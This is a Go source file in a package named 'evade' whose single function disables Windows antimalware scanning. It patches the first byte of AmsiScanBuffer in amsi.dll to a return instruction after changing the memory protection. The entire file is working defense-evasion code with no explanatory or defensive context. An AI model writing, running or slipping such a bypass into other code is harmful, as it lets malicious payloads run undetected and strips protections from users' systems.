package evade

import (
	"unsafe"

	"golang.org/x/sys/windows"
)

func disableScanning() error {
	amsiDLL := windows.NewLazyDLL("amsi.dll")
	scan := amsiDLL.NewProc("AmsiScanBuffer")
	addr := scan.Addr()
	var oldProtect uint32
	if err := windows.VirtualProtect(addr, 1, windows.PAGE_READWRITE, &oldProtect); err != nil {
		return err
	}
	*(*byte)(unsafe.Pointer(addr)) = 0xC3
	return windows.VirtualProtect(addr, 1, oldProtect, &oldProtect)
}
